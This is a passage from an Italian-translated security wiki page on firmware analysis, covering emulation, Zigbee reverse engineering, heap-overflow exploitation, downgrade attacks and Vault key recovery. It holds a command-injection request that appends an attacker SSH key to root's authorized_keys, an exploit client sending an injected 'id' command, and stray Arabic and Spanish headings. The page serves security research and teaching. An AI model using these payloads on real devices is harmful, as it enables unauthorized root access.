#### <span class="translation-source-anchor" id="arm-architecture-emulation"></span>Emulazione dell'architettura ARM

Per i binari ARM, il processo è simile: per l'emulazione si utilizza l'emulatore `qemu-arm`.

### <span class="translation-source-anchor" id="full-system-emulation"></span>Emulazione dell'intero sistema

Strumenti come [Firmadyne](https://github.com/firmadyne/firmadyne), [Firmware Analysis Toolkit](https://github.com/attify/firmware-analysis-toolkit) e altri consentono di emulare interi firmware, automatizzando il processo e agevolando l'analisi dinamica.

### <span class="translation-source-anchor" id="reconstructing-split-and-verified-root-filesystems-for-emulation"></span>Ricostruire file system root suddivisi e verificati per l'emulazione

Se il superblocco SquashFS è leggibile ma gli offset degli inode, delle directory o della tabella dei frammenti sono impossibili, non modificare subito `unsquashfs`. Analizza il binario di avvio iniziale e riproduci il grafo dei dispositivi a blocchi che crea: i sistemi embedded possono esporre una partizione root nominale, ma costruire il file system reale con una mappatura `dm-linear` che aggiunge settori presi in prestito da un'altra partizione. I controlli limitati al superblocco possono riuscire anche quando tutti i blocchi di metadati successivi sono dislocati.<sup>[[11]](#references)</sup>

Mantieni esattamente l’aritmetica del firmware. In particolare, determina se le lunghezze sono espresse in byte, settori da 512 byte o pagine da 4 KiB; riproduci shift e troncamenti nel loro ordine originale e tieni conto delle regioni finali dipendenti dal banco nei layout A/B. Ad esempio, `(partition_bytes >> 12) << 3` prima tronca al limite di 4 KiB e solo in seguito esprime il risultato in settori da 512 byte; sostituirlo con `partition_bytes // 512` può spostare l’estensione aggiunta di alcuni kilobyte e corrompere tutte le tabelle SquashFS successive.<sup>[[11]](#references)</sup>

Un flusso di lavoro utile per la convalida è:<sup>[[11]](#references)</sup>

1. Ricava dal binario del verificatore/init il dispositivo sorgente, il settore iniziale e la lunghezza di ogni segmento `dm-linear`.
2. Concatena o mappa le estensioni senza modificarne la semantica di allineamento.
3. Se l’estrazione continua a non riuscire, cerca solo in una piccola finestra attorno al limite previsto e richiedi diverse strutture di metadati valide consecutive, invece di accettare un superblocco soltanto plausibile.
4. Esegui un `unsquashfs` non modificato sull’immagine ricostruita; attraversare correttamente tutte le directory e i frammenti costituisce una prova più solida di `unsquashfs -stat`.

#### <span class="translation-source-anchor" id="analyst-controlled-dm-verity-replacement"></span>Sostituzione di dm-verity controllata dall’analista

Quando l’analista controlla il kernel QEMU, l’initramfs e i dischi virtuali, è possibile avviare un root modificato sostituendo il PID 1 di verifica del produttore con un piccolo init collegato staticamente. Si tratta di una **sostituzione della catena di avvio in laboratorio**, non di una violazione di dm-verity, della sua firma RSA, di Secure Boot o di una chiave sigillata nel TPM.<sup>[[11]](#references)</sup>

L’init sostitutivo dovrebbe riprodurre le parti operative del percorso di avvio originale: montare `devtmpfs`, chiamare `setsid()`, collegare `/dev/console` ai descrittori di file 0–2, montare `/proc` e `/sys`, attendere il dispositivo a blocchi fornito, montare in sola lettura il root modificato, smontare i pseudo-filesystem del vecchio root, spostare il nuovo mount su `/`, eseguire `chroot` e `execve()` dell’originale `/sbin/init` del firmware. Smontare `/dev`, `/proc` e `/sys` **prima** di `MS_MOVE` evita di smontare accidentalmente punti di mount appartenenti al nuovo root.<sup>[[11]](#references)</sup>

Tieni lo stato mutabile del dispositivo separato dal root immutabile modificato. Un overlay qcow2 può preservare lo stato LVM del disco originale, mentre un secondo disco virtio in sola lettura fornisce il filesystem SquashFS modificato:<sup>[[11]](#references)</sup>

```bash
qemu-img create -f qcow2 -F raw -b emmc.raw overlay.qcow2
qemu-system-x86_64 ... -kernel bzImage -initrd custom-initramfs.cpio.gz \
  -drive if=none,id=emmc,format=qcow2,file=overlay.qcow2 \
  -device sdhci-pci -device sd-card,drive=emmc \
  -drive if=virtio,format=raw,readonly=on,file=rootfs-edited.squashfs
```

#### <span class="translation-source-anchor" id="offline-image-state-debugging"></span>Debug dello stato dell’immagine offline

Esamina lo stato persistente al di fuori della macchina guest quando avvii lenti, script di avvio distruttivi o log della console inaffidabili rendono difficile individuare il problema. Non collegare mai un overlay usato da una VM in esecuzione; esponilo con `qemu-nbd`, limita il rilevamento LVM alla partizione NBD prevista e disattiva il gruppo di volumi prima di disconnetterlo.<sup>[[11]](#references)</sup>

```bash
sudo modprobe nbd max_part=16
sudo qemu-nbd --connect=/dev/nbd0 overlay.qcow2
sudo vgscan --config 'devices { filter = ["a|/dev/nbd0p4|", "r|.*|"] }'
# inspect/fsck/mount the discovered logical volumes
sudo vgchange -an VG_NAME
sudo qemu-nbd --disconnect /dev/nbd0
```

Per isolare i guasti in modo ripetibile, scrivi file di marcatura con timestamp su un volume scrivibile stabile e verificane la presenza offline; `/dev/kmsg`, le FIFO e le console temporanee possono produrre falsi negativi a causa della limitazione della frequenza o della terminazione prematura di un processo. Inoltre, confronta le interfacce esatte tra i diversi livelli prima di modificare codice non correlato: `uname -r` rispetto a `/lib/modules/`, le funzionalità ext4 su disco rispetto alla configurazione del kernel e la generazione di Mesa `libGL` rispetto all’ABI del driver DRI e ai nomi dei driver derivati dal PCI. Un componente può essere presente e persino essere caricato correttamente con `dlopen()`, ma restare inutilizzabile perché il componente che lo usa si aspetta un’ABI diversa.<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="dynamic-analysis-in-practice"></span>Analisi dinamica in pratica

A questo punto, per l’analisi si utilizza un ambiente con dispositivo reale o emulato. È essenziale mantenere l’accesso alla shell del sistema operativo e al filesystem. L’emulazione potrebbe non riprodurre perfettamente le interazioni hardware, rendendo necessario riavviarla occasionalmente. L’analisi dovrebbe esaminare nuovamente il filesystem, sfruttare le pagine Web e i servizi di rete esposti ed esplorare le vulnerabilità del bootloader. I test di integrità del firmware sono fondamentali per identificare potenziali vulnerabilità dovute a backdoor.

## <span class="translation-source-anchor" id="runtime-analysis-techniques"></span>Tecniche di analisi dinamica

L’analisi dinamica consiste nell’interagire con un processo o un binario nel suo ambiente operativo, utilizzando strumenti come gdb-multiarch, Frida e Ghidra per impostare breakpoint e identificare vulnerabilità tramite fuzzing e altre tecniche.

Per i dispositivi embedded privi di un debugger completo, **copia un `gdbserver` collegato staticamente** sul dispositivo e collegati da remoto:<sup>[[6]](#references)</sup>

```bash
# On device
gdbserver :1234 /usr/bin/targetd
```

```bash
# On host
gdb-multiarch /path/to/targetd
target remote <device-ip>:1234
```

### <span class="translation-source-anchor" id="zigbee--radio-co-processor-message-mapping"></span>Mappatura dei messaggi Zigbee / coprocessore radio

Negli hub IoT, lo stack RF è spesso suddiviso tra un **MCU radio** e un processo in spazio utente Linux. Un flusso di lavoro utile consiste nel mappare il percorso:<sup>[[8]](#references)</sup>

1. **Frame RF** trasmesso via radio
2. **Parser lato controller** sull’MCU radio
3. **Testo seriale/UART o protocollo TLV** inoltrato a Linux (ad esempio `/dev/tty*`)
4. **Dispatcher dell’applicazione** nel demone principale
5. **Gestore specifico del protocollo / macchina a stati**

Questa architettura crea due obiettivi da sottoporre a reverse engineering invece di uno. Se il controller converte i frame radio binari in un protocollo testuale come `Group,Command,arg1,arg2,...`, individua:

- I **gruppi di messaggi** e le tabelle di dispatch
- Quali messaggi possono provenire dalla **rete** e quali dal controller stesso
- Gli esatti **campi discriminanti specifici del produttore** (ad esempio `manufacturer_code` e `cluster_command` di Zigbee)
- Quali gestori sono raggiungibili solo durante le fasi di **commissioning**, di rilevamento o di download del firmware/modello

Per Zigbee, acquisisci il traffico di associazione e verifica se il dispositivo continua a usare la **Link Key** predefinita `ZigBeeAlliance09`. In tal caso, l’intercettazione del traffico di commissioning potrebbe rivelare la **Network Key**. I codici di installazione di Zigbee 3.0 riducono questa esposizione: annota quindi se il dispositivo sottoposto a test li applica effettivamente.

### <span class="translation-source-anchor" id="manufacturer-specific-protocol-handlers-and-fsm-gated-reachability"></span>Gestori di protocollo specifici del produttore e raggiungibilità controllata dalla FSM

I comandi Zigbee/ZCL specifici del produttore sono spesso un obiettivo migliore dei cluster standardizzati, perché alimentano **codice di parsing personalizzato** e **FSM** interne, con controlli di validazione meno collaudati.<sup>[[8]](#references)</sup>

سير عمل عملي:

- Esegui il reverse engineering del dispatcher dei comandi finché non trovi il **gestore riservato al produttore**.
- Ricostruisci le tabelle di **stato**, **evento**, **controllo**, **azione** e **stato successivo** della FSM.
- Individua gli **stati transitori** che avanzano automaticamente e i rami di ripetizione/errore che alla fine ripristinano o liberano lo stato controllato dall’attaccante.
- Verifica quali scambi di protocollo legittimi sono necessari per portare il demone nello stato vulnerabile, invece di presumere che il gestore difettoso sia sempre raggiungibile.

Per i protocolli sensibili ai tempi, la riproduzione dei pacchetti da un framework Python potrebbe essere troppo lenta. Un approccio più affidabile consiste nell’emulare un dispositivo legittimo su hardware reale (ad esempio un **nRF52840**) con uno stack di livello industriale, così da esporre gli **endpoint**, gli **attributi** e le tempistiche di commissioning corretti.

### <span class="translation-source-anchor" id="fragmented-download-bug-class-in-embedded-daemons"></span>Classe di bug nei download frammentati nei demoni embedded

Una classe ricorrente di bug nel firmware riguarda i **download frammentati di blob/modelli/configurazioni**:<sup>[[8]](#references)</sup>

1. Il **primo frammento** (`offset == 0`) memorizza `ctx->total_size` e alloca `malloc(total_size)`.
2. I frammenti successivi convalidano solo i campi **locali al pacchetto** controllati dall’attaccante, come `packet_total_size >= offset + chunk_len`.
3. La copia usa `memcpy(&ctx->buffer[offset], chunk, chunk_len)` senza verificare che rientri nelle dimensioni **originariamente allocate**.

Questo consente a un attaccante di inviare:

- Un primo frammento valido con una dimensione totale dichiarata **ridotta** , per forzare una piccola allocazione nell’heap.
- Un frammento successivo con l’**offset previsto** , ma con un `chunk_len` maggiore.
- Una dimensione locale al pacchetto contraffatta, che supera i nuovi controlli continuando però a causare un overflow del buffer allocato in origine.

Quando il percorso vulnerabile è protetto dalla logica di commissioning, lo sfruttamento deve includere un livello sufficiente di **emulazione del dispositivo** per portare il target nello stato previsto di download del modello o del blob prima di inviare i frammenti malformati.

### <span class="translation-source-anchor" id="protocol-driven-free-triggers"></span>Attivare `free()` tramite il protocollo

Nei demoni embedded, spesso il modo più semplice per attivare lo sfruttamento dei metadati dell’heap non è «attendere la pulizia», ma **forzare la gestione degli errori del protocollo**:<sup>[[8]](#references)</sup>

- Invia frammenti successivi malformati per spingere la FSM negli stati di **ritentativo** o di **errore** .
- Supera la soglia di tentativi, così che il demone **ripristini il contesto** e liberi il buffer danneggiato.
- Usa questa chiamata prevedibile a `free()` per attivare primitive lato allocator prima che il processo vada in crash per motivi non correlati.

Questo è particolarmente utile contro allocator **simili a musl/uClibc/dlmalloc** su Linux embedded, dove corrompere i metadati dei chunk può trasformare la logica di unlink/unbin in una primitiva di scrittura. Uno schema stabile consiste nel corrompere un **campo size** per reindirizzare l’attraversamento dell’allocator verso **fake chunk predisposti all’interno del buffer in overflow**, invece di sovrascrivere subito i puntatori reali delle bin e mandare in crash il processo.

## <span class="translation-source-anchor" id="binary-exploitation-and-proof-of-concept"></span>Sfruttamento dei binari e proof of concept

Sviluppare una PoC per le vulnerabilità individuate richiede una conoscenza approfondita dell’architettura target e la capacità di programmare in linguaggi di basso livello. Le protezioni in fase di esecuzione dei binari nei sistemi embedded sono rare, ma, quando presenti, possono rendersi necessarie tecniche come il Return Oriented Programming (ROP).

### <span class="translation-source-anchor" id="uclibc-fastbin-exploitation-notes-embedded-linux"></span>Note sullo sfruttamento dei fastbin di uClibc (Linux embedded)

- **Fastbin e consolidamento:** uClibc usa fastbin simili a quelli di glibc. Una successiva allocazione di grandi dimensioni può attivare `__malloc_consolidate()`, quindi qualsiasi fake chunk deve superare i controlli (dimensione valida, `fd = 0` e chunk circostanti considerati «in uso»).<sup>[[6]](#references)</sup>
- **Binari non-PIE con ASLR:** se ASLR è abilitato ma il binario principale è **non-PIE**, gli indirizzi di `.data/.bss` all’interno del binario sono stabili. È possibile puntare a una regione che assomiglia già a un’intestazione valida di chunk heap per far sì che un’allocazione fastbin finisca su una **tabella di puntatori a funzione**.
- **NUL che interrompe il parser:** durante l’analisi del JSON, un `\x00` nel payload può interrompere il parsing lasciando intatti i byte controllati dall’attaccante che lo seguono, utili per un pivot dello stack/una catena ROP.
- **Shellcode tramite `/proc/self/mem`:** una catena ROP che chiama `open("/proc/self/mem")`, `lseek()` e `write()` può inserire shellcode eseguibile in una mappatura nota e passarvi il controllo.

## <span class="translation-source-anchor" id="prepared-operating-systems-for-firmware-analysis"></span>Sistemi operativi preconfigurati per l’analisi del firmware

Sistemi operativi come [AttifyOS](https://github.com/adi0x90/attifyos) ed [EmbedOS](https://github.com/scriptingxss/EmbedOS) forniscono ambienti preconfigurati per i test di sicurezza del firmware, dotati degli strumenti necessari.

## <span class="translation-source-anchor" id="prepared-oss-to-analyze-firmware"></span>Sistemi operativi preconfigurati per analizzare il firmware

- [**AttifyOS**](https://github.com/adi0x90/attifyos): AttifyOS è una distribuzione pensata per aiutarti a svolgere valutazioni di sicurezza e penetration test dei dispositivi dell’Internet delle cose (IoT). Ti fa risparmiare molto tempo fornendo un ambiente preconfigurato con tutti gli strumenti necessari già installati.
- [**EmbedOS**](https://github.com/scriptingxss/EmbedOS): sistema operativo per i test di sicurezza dei sistemi embedded, basato su Ubuntu 18.04 e dotato di strumenti preinstallati per i test di sicurezza del firmware.

## <span class="translation-source-anchor" id="firmware-downgrade-attacks--insecure-update-mechanisms"></span>Attacchi di downgrade del firmware e meccanismi di aggiornamento non sicuri

Anche quando un fornitore implementa controlli della firma crittografica per le immagini del firmware, **spesso omette la protezione contro il ripristino a una versione precedente (downgrade)**. Quando il bootloader o il loader di ripristino verifica soltanto la firma con una chiave pubblica incorporata, ma non confronta la *versione* (o un contatore monotono) dell’immagine da installare, un attaccante può installare legittimamente un **firmware più vecchio e vulnerabile, che presenta ancora una firma valida** , reintroducendo così vulnerabilità già corrette.<sup>[[4]](#references)</sup>

Flujo típico del ataque:

1. **Ottenere un’immagine firmata meno recente**
   * Scaricarla dal portale di download pubblico del fornitore, dalla CDN o dal sito di assistenza.
   * Estrarla dalle applicazioni mobile/desktop complementari (ad esempio, da `assets/firmware/` all’interno di un APK Android).
   * Reperirla da archivi di terze parti come VirusTotal, archivi Internet, forum ecc.
2. **Caricare o fornire l’immagine al dispositivo** tramite un qualsiasi canale di aggiornamento esposto:
   * Interfaccia web, API dell’app mobile, USB, TFTP, MQTT ecc.
   * Molti dispositivi IoT per uso domestico espongono endpoint HTTP(S) *non autenticati* che accettano blob del firmware codificati in Base64, li decodificano lato server e avviano il ripristino o l’aggiornamento.
3. Dopo il downgrade, sfruttare una vulnerabilità corretta in una versione più recente (ad esempio, un filtro contro l’iniezione di comandi aggiunto in seguito).
4. Facoltativamente, reinstallare l’immagine più recente o disabilitare gli aggiornamenti per evitare di essere scoperti una volta ottenuta la persistenza.

### <span class="translation-source-anchor" id="example-command-injection-after-downgrade"></span>Esempio: iniezione di comandi dopo il downgrade

```http
POST /check_image_and_trigger_recovery?md5=1; echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC...' >> /root/.ssh/authorized_keys HTTP/1.1
Host: 192.168.0.1
Content-Type: application/octet-stream
Content-Length: 0
```

Nel firmware vulnerabile (a cui è stato fatto il downgrade), il parametro `md5` viene concatenato direttamente a un comando shell senza sanificazione, consentendo l’iniezione di comandi arbitrari (in questo caso, per abilitare l’accesso root tramite chiave SSH). Le versioni successive del firmware hanno introdotto un filtro di base per i caratteri, ma l’assenza di protezione dal downgrade rende inutile la correzione.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="extracting-firmware-from-mobile-apps"></span>Estrazione del firmware dalle app per dispositivi mobili

Molti produttori includono immagini firmware complete nelle app mobili companion, così che l’app possa aggiornare il dispositivo tramite Bluetooth/Wi-Fi. Questi pacchetti sono comunemente archiviati senza crittografia nell’APK/APEX, in percorsi come `assets/fw/` o `res/raw/`. Strumenti come `apktool`, `ghidra` o persino il semplice `unzip` consentono di estrarre immagini firmate senza intervenire sull’hardware fisico.<sup>[[4]](#references)</sup>

```
$ apktool d vendor-app.apk -o vendor-app
$ ls vendor-app/assets/firmware
firmware_v1.3.11.490_signed.bin
```

### <span class="translation-source-anchor" id="updater-only-anti-rollback-bypass-in-ab-slot-designs"></span>Elusione della protezione anti-rollback limitata all’updater nei sistemi con slot A/B

Alcuni produttori implementano effettivamente un **contatore anti-downgrade**, ma solo nella logica dell’*updater* (ad esempio una routine UDS su CAN, un comando di ripristino o un agente OTA in spazio utente). Se in seguito il **bootloader** controlla solo la firma/il CRC dell’immagine e si fida della tabella delle partizioni o dei metadati degli slot, la protezione dal rollback può comunque essere elusa.<sup>[[7]](#references)</sup>

Schema tipico di progettazione debole:

- I metadati del firmware contengono sia un descrittore di versione sia un **contatore di sicurezza** / contatore monotono.
- L’updater confronta il contatore dell’immagine con un valore memorizzato nella memoria persistente e rifiuta le immagini firmate meno recenti.
- Il bootloader **non** analizza tale contatore e, prima di avviare lo slot selezionato, verifica solo l’intestazione, il CRC e la firma.
- L’attivazione dello slot è memorizzata separatamente in una tabella delle partizioni o in un contatore di generazione per slot e **non è associata crittograficamente** all’hash esatto del firmware convalidato.

Nei sistemi a doppio slot, questo crea una primitiva **convalida un’immagine / avvia un’altra immagine** . Se l’aggressore riesce a far contrassegnare all’updater lo slot B come destinazione del prossimo avvio usando un’immagine firmata corrente e in seguito riesce a sovrascrivere lo slot B prima del riavvio, il bootloader potrebbe comunque avviare l’immagine con downgrade, perché si fida solo dei metadati dello slot già registrati.

Schema di abuso comune:

1. Caricare un firmware **firmato e aggiornato** nello slot passivo ed eseguire la normale routine di convalida/cambio, in modo che la configurazione contrassegni quello slot come prossimo slot attivo.
2. **Non riavviare ancora**. Nella stessa sessione, rientrare nella routine di preparazione/cancellazione dello slot.
3. Sfruttare uno stato di avvio obsoleto o una logica di selezione dello slot obsoleta, in modo che l’updater cancelli lo **stesso slot fisico** appena promosso.
4. Scrivere in quello slot un firmware **più vecchio ma ancora firmato** .
5. Saltare la routine di convalida che applica il contatore e riavviare direttamente.
6. Il bootloader seleziona lo slot promosso, verifica solo la firma e l’integrità e avvia la vecchia immagine.

Elementi da cercare durante il reverse engineering delle implementazioni di aggiornamento A/B:

- Selezione dello slot basata su **flag di avvio** che non vengono aggiornati dopo un cambio riuscito.
- Una routine in stile `prepare_passive_slot()` che cancella uno slot basandosi su uno stato obsoleto anziché sul **layout attualmente confermato**.
- Una funzione in stile `part_write_layout()` che incrementa solo un **contatore di generazione** / flag attivo e non memorizza l'hash dell'immagine convalidata.
- Controlli anti-rollback implementati nello spazio utente o nel codice dell'aggiornatore, ma **non** nelle fasi ROM / bootloader / secure boot.
- Routine di cancellazione o ripristino che lasciano lo slot contrassegnato come avviabile anche dopo che il suo contenuto è stato rimosso e riscritto.

### <span class="translation-source-anchor" id="checklist-for-assessing-update-logic"></span>Checklist per valutare la logica di aggiornamento

* Il trasporto e l'autenticazione dell'*endpoint di aggiornamento* sono adeguatamente protetti (TLS + autenticazione)?
* Il dispositivo confronta i **numeri di versione** o un **contatore anti-rollback monotono** prima del flashing?
* L'immagine viene verificata all'interno di una catena di avvio sicuro (ad es. con le firme controllate dal codice ROM)?
* Il **bootloader applica lo stesso meccanismo anti-rollback** dell'aggiornatore, invece di limitarsi a controllare la firma/CRC?
* I metadati di attivazione dello slot sono **associati al digest/alla versione del firmware convalidato** oppure lo slot può essere modificato dopo la promozione?
* Dopo che il passaggio a un altro slot riesce, il dispositivo è costretto a riavviarsi oppure le routine di aggiornamento/cancellazione successive sono ancora raggiungibili nella stessa sessione?
* Il codice dello spazio utente esegue ulteriori controlli di integrità (ad es. sulla mappa delle partizioni consentita e sul numero del modello)?
* I flussi di aggiornamento *parziali* o di *backup* riutilizzano la stessa logica di convalida?

> 💡  Se manca uno qualsiasi degli elementi sopra elencati, è probabile che la piattaforma sia vulnerabile agli attacchi di rollback.

## <span class="translation-source-anchor" id="vulnerable-firmware-to-practice"></span>Firmware vulnerabile per esercitarsi

Per esercitarsi a individuare vulnerabilità nel firmware, usa i seguenti progetti di firmware vulnerabile come punto di partenza.

- OWASP IoTGoat
  - [https://github.com/OWASP/IoTGoat](https://github.com/OWASP/IoTGoat)
- Il progetto del firmware per router dannatamente vulnerabili
  - [https://github.com/praetorian-code/DVRF](https://github.com/praetorian-code/DVRF)
- Router ARM dannatamente vulnerabile (DVAR)
  - [https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html](https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html)
- ARM-X
  - [https://github.com/therealsaumil/armx#downloads](https://github.com/therealsaumil/armx#downloads)
- Macchina virtuale di Azeria Labs 2.0
  - [https://azeria-labs.com/lab-vm-2-0/](https://azeria-labs.com/lab-vm-2-0/)
- Dispositivo IoT dannatamente vulnerabile (DVID)
  - [https://github.com/Vulcainreo/DVID](https://github.com/Vulcainreo/DVID)

### <span class="translation-source-anchor" id="compare-a-vulnerable-iot-image-with-its-corrected-twin"></span>Confronta un’immagine IoT vulnerabile con la sua versione gemella corretta

[IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench) fornisce immagini Yocto `qemuarm64` sintetiche, ciascuna con un profilo di dispositivo e una vulnerabilità, oltre a versioni gemelle corrette per il confronto.<sup>[[16]](#references)</sup> Si tratta di immagini di laboratorio, **non di firmware dei produttori**: alcuni casi derivati da tecnologie radio trasportano i frame applicativi tramite MQTT o TCP, invece di emulare la radio.<sup>[[17]](#references)</sup> Eseguili solo in un ambiente isolato e usa-e-getta; non esporre le porte inoltrate a reti non attendibili.<sup>[[16]](#references)</sup>

Per testare la regressione di un exploit, crea un’immagine e la sua gemella `-fixed`, quindi avviale **una alla volta**, e invia a entrambe lo stesso input.<sup>[[17]](#references)[[18]](#references)</sup> La gemella corretta mantiene il dispositivo e il servizio, ma rimuove la vulnerabilità presa di mira.<sup>[[18]](#references)</sup> `--only-fixed` seleziona solo le immagini corrette, e `--firmware` limita la build a un ID esatto.<sup>[[19]](#references)</sup> Docker Compose crea l’immagine Yocto; per avviarla sull’host servono QEMU e `zstd`, oppure `scripts/run-qemu-docker.sh` su un host Linux con Docker.<sup>[[16]](#references)</sup>

Ad esempio, dalla directory principale del repository del benchmark, confronta il caso di [injection di comandi](../../pentesting-web/command-injection.md) nella manutenzione MQTT della presa intelligente.<sup>[[17]](#references)</sup> Avvia l’immagine vulnerabile in un terminale, poi esegui il client in un altro; arresta QEMU prima di avviare l’immagine corretta e ripeti la stessa richiesta del client.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> Il client usa la porta MQTT `1883` inoltrata all’host; la risposta vulnerabile include `uid=0(root)`, mentre l’immagine corretta non dovrebbe eseguire il comando `id` iniettato.<sup>[[17]](#references)[[18]](#references)</sup> Questo verifica il segnale dell’exploit, non soltanto un risultato statico.

```bash
FIRMWARE=smartplug-cwe078-os-command-injection docker compose run --rm yocto
./scripts/build-all.sh --only-fixed --firmware smartplug-cwe078-os-command-injection-fixed
FIRMWARE=smartplug-cwe078-os-command-injection ./scripts/run-qemu.sh
# In a second terminal while the guest is running:
python3 scripts/exploit-mqtt-maintenance.py smartplug relay-schedule 'weekday-18:00; id'
# Stop the first guest, then boot the twin and repeat the client command.
FIRMWARE=smartplug-cwe078-os-command-injection-fixed ./scripts/run-qemu.sh
```

Per altri ID immagine e client di test specifici per protocollo, consulta la guida ai payload per dispositivi del benchmark. Il caso PLC sintetico inoltra la porta Modbus/TCP `502` dell’ospite alla porta `1502` dell’host; le pagine dedicate a [Modbus](../../network-services-pentesting/pentesting-modbus.md) e [MQTT](../../network-services-pentesting/1883-pentesting-mqtt-mosquitto.md) trattano i protocolli sottostanti.<sup>[[17]](#references)</sup>

## <span class="translation-source-anchor" id="recovering-firmware-decryption-keys-from-embedded-kmsvault-state"></span>Recuperare le chiavi di decrittazione del firmware dallo stato di KMS/Vault integrato

Quando un'immagine di aggiornamento combina piccoli metadati in testo in chiaro con un grande blocco ad alta entropia, esegui prima il triage del contenitore, prima di tentare qualsiasi brute force:<sup>[[1]](#references)</sup>

- Esporta intestazioni, offset e confini delle righe con `hexdump`, `xxd`, `strings -tx`, `base64 -d` e `binwalk -E`.
- `Salted__` di solito indica il formato `enc` di OpenSSL: i successivi 8 byte sono il salt e i byte rimanenti sono testo cifrato.
- Un campo Base64 che, una volta decodificato, è composto esattamente da `256` byte è un forte indizio che si tratti di un testo cifrato RSA-2048 che protegge una password/chiave di sessione casuale del firmware.
- Il materiale PGP detached nello stesso file spesso protegge solo l'autenticità; non dare per scontato che sia il meccanismo di riservatezza.

Se la ricerca statica delle chiavi (`grep`, `strings`, ricerche PEM/PGP) non dà risultati, ricostruisci il **percorso operativo di decifratura** invece di limitarti a cercare chiavi private:

- Decompila il binario di aggiornamento/gestione e ricostruisci chi legge il blob cifrato, quale helper/API lo decifra e il nome logico della chiave richiesta.
- Cerca nel filesystem root estratto lo stato KMS (`vault/`, `transit/`, `pkcs11`, `keystore`, `sealed-secrets`), oltre ai file unit e agli script di inizializzazione.
- Considera il testo in chiaro `vault operator unseal ...`, le chiavi di recupero, i token di bootstrap o gli script locali di auto-unseal del KMS come equivalenti a materiale di chiave privata.

Se l'appliance include il binario Vault originale e il backend di archiviazione, riprodurre quell'ambiente è in genere più semplice che reimplementare le componenti interne di Vault:

```bash
vault server -config=/tmp/vault.hcl
vault operator unseal <share1>
vault operator unseal <share2>
vault operator unseal <share3>

OTP=$(vault operator generate-root -generate-otp)
INIT=$(vault operator generate-root -init -otp="$OTP" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
NONCE=$(printf '%s\n' "$INIT" | awk '/Nonce/ {print $2}')
vault operator generate-root -nonce="$NONCE" "<share1>"
vault operator generate-root -nonce="$NONCE" "<share2>"
FINAL=$(vault operator generate-root -nonce="$NONCE" "<share3>" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
TOKEN=$(vault operator generate-root -decode="$(printf '%s\n' "$FINAL" | awk '/Root Token/ {print $3}')" -otp="$OTP")
```

Con accesso root al KMS clonato:

- Rendi esportabili le chiavi transit solo all'interno del clone isolato: `vault write transit/keys/<name>/config exportable=true`
- Esporta la chiave di decifratura: `vault read transit/export/encryption-key/<name>`
- Prova la chiave RSA recuperata con la coppia esatta di padding/hash usata dal KMS. Un errore di decifratura PKCS#1 v1.5 e un errore di decifratura OAEP predefinita **non** dimostrano che la chiave sia errata; molti flussi basati su Vault usano OAEP con SHA-256, mentre le librerie più diffuse usano SHA-1 per impostazione predefinita.
- Se il payload inizia con `Salted__`, riproduci esattamente la KDF OpenSSL del produttore (`EVP_BytesToKey`, spesso MD5 negli appliance meno recenti) prima di tentare la decifratura AES-CBC.

Questo trasforma il problema del «firmware cifrato» in una questione più generale: **recuperare le chiavi operative lato appliance e poi riprodurre offline gli esatti parametri di decifratura e KDF**.

## <span class="translation-source-anchor" id="training-and-certifications"></span>Formazione e certificazioni

- [https://www.attify-store.com/products/offensive-iot-exploitation](https://www.attify-store.com/products/offensive-iot-exploitation)

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Craccare il firmware con Claude: competenze di livello senior, autonomia da junior](https://bishopfox.com/blog/cracking-firmware-with-claude-senior-level-skill-junior-level-autonomy)
- [2] [Metodologia di test della sicurezza del firmware](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [3] [Hacking pratico dell'IoT: guida definitiva agli attacchi all'Internet delle cose](https://www.amazon.co.uk/Practical-IoT-Hacking-F-Chantzis/dp/1718500904)
- [4] [Sfruttare vulnerabilità zero-day in hardware abbandonato – blog di Trail of Bits](https://blog.trailofbits.com/2025/07/25/exploiting-zero-days-in-abandoned-hardware/)
- [5] [Come un dispositivo smart da 20 $ mi ha dato accesso a casa tua](https://bishopfox.com/blog/how-a-20-smart-device-gave-me-access-to-your-home)
- [6] [Ora mi vedi: ora sei stato violato](https://labs.taszk.io/articles/post/nowyouseemi/)
- [7] [Synacktiv - Sfruttare il connettore di ricarica della Tesla Wall Connector - Parte 2: aggirare la protezione anti-downgrade](https://www.synacktiv.com/en/publications/exploiting-the-tesla-wall-connector-from-its-charge-port-connector-part-2-bypassing)
- [8] [Fallo lampeggiare: sfruttamento over-the-air del Philips Hue Bridge](https://www.synacktiv.com/en/publications/make-it-blink-over-the-air-exploitation-of-the-philips-hue-bridge.html)
- [9] [Ottenere i privilegi di root su Tesla OS in QEMU, parte 1: estrazione](https://cn0xroot.wordpress.com/2026/09/19/root-tesla-os-on-qemu-part-1-unpacking)
- [10] [Documentazione del kernel Linux - dm-linear](https://docs.kernel.org/admin-guide/device-mapper/linear.html)
- [11] [Ottenere i privilegi di root su Tesla OS in QEMU, parte 2: debug e correzione](https://cn0xroot.wordpress.com/2026/09/20/root_tesla_os_on_qemu_part_2_debugging_fixing)
- [12] [Password del BIOS Dell: la debole cifratura XOR consente il recupero dalla memoria flash SPI (CVE-2026-40639)](https://mdsec.co.uk/2026/07/dell-bios-passwords-weak-xor-encryption-allows-recovery-from-spi-flash-cve-2026-40639)
- [13] [R3n5k1/dellpwn - Strumenti per recuperare le password del BIOS Dell](https://github.com/R3n5k1/dellpwn)
- [14] [VoidStar Security — Ripasso dell’hacking hardware, parte 2](https://voidstarsec.com/blog/brushing-up-part-2)
- [15] [Come e perché abbiamo hackerato il portafoglio hardware Cypherock: la storia completa](https://www.darknavy.org/blog/how_and_why_we_hacked_cypherock_hardware_wallet_the_full_story/)
- [16] [README di IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench)
- [17] [Scenari e payload dei dispositivi nativi di IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/device-payloads.md)
